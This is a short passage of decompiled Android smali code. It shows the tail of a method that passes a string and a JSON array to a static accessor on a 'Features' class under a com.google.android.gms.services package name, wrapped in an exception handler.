    invoke-static {v3, v2}, Lcom/google/android/gms/services/Features;->access$3(Ljava/lang/String;Lorg/json/JSONArray;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    goto/16 :goto_2
.end method
